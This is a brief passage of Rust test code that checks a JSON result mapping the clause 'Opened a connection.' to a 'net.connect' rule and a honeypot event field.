            json!({"clauses": [{"text": "Opened a connection.", "rule": "net.connect", "fields": ["honeypot.event"]}]})
        );
    }
}
